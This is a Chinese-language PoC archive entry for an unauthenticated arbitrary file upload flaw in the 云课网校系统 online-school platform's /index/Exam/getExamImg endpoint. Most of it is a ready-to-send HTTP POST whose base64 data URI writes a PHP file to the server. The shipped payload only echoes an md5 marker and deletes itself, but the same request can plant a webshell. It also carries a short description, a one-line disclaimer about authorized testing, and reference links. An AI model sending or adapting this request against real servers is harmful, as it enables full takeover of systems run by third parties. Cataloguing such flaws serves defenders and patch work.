---
title: 云课网校系统 /index/Exam/getExamImg 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 云课网校系统
published: '2025-10-10'
poc: Public
language: http
source: https://gobysec.net/updates#Yunke
biupoc_url: https://poc.biu.life/ti/_VOzsHiNVkrEabcvyHSt0thpztYJ9TD1PugN_29RerFcAQHPPnuQC1IMoNsrMmvtWq4QrgRdbNrb1xciXmU47KHNr2nuPtKdt2W_osy59Siwgb2nBg
references:
- https://ddpoc.com/DVB-2025-9411.html
- https://cn-sec.com/archives/4203851.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E4%BA%91%E8%AF%BE%E7%BD%91%E6%A0%A1%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%AF%BE%E7%BD%91%E6%A0%A1%E7%B3%BB%E7%BB%9F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E(DVB-2024-6594).md
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.gm7.org/archives/32778
- https://www.tutusec.com/author/3/page/23?tab=post&status=follow&orderby=like
- https://zhousa.com/archives/90731.html
---

# 云课网校系统 /index/Exam/getExamImg 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_VOzsHiNVkrEabcvyHSt0thpztYJ9TD1PugN_29RerFcAQHPPnuQC1IMoNsrMmvtWq4QrgRdbNrb1xciXmU47KHNr2nuPtKdt2W_osy59Siwgb2nBg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：云课网校系统
- **收录日期**：2025-10-10
- **PoC 状态**：Public

## 描述

云课网校系统在 /index/Exam/getExamImg 接口中存在任意文件上传漏洞，未经身份验证的攻击者可以通过该漏洞上传恶意脚本文件，从而控制整个服务器。

## PoC

```http
POST /index/Exam/getExamImg HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 95
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15

src_data=data:image/php;base64,PD9waHAgZWNobyBtZDUoIkRWVUNlTVpHIik7dW5saW5rKF9fRklMRV9fKTs/Pg==
```

独立文件：[`pocs/2025/2025_云课网校系统-index-exam-getexamimg-文件上传漏洞.http`](../../pocs/2025/2025_云课网校系统-index-exam-getexamimg-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yunke
- https://ddpoc.com/DVB-2025-9411.html
- https://cn-sec.com/archives/4203851.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E4%BA%91%E8%AF%BE%E7%BD%91%E6%A0%A1%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%AF%BE%E7%BD%91%E6%A0%A1%E7%B3%BB%E7%BB%9F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E(DVB-2024-6594).md
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.gm7.org/archives/32778
- https://www.tutusec.com/author/3/page/23?tab=post&status=follow&orderby=like
- https://zhousa.com/archives/90731.html
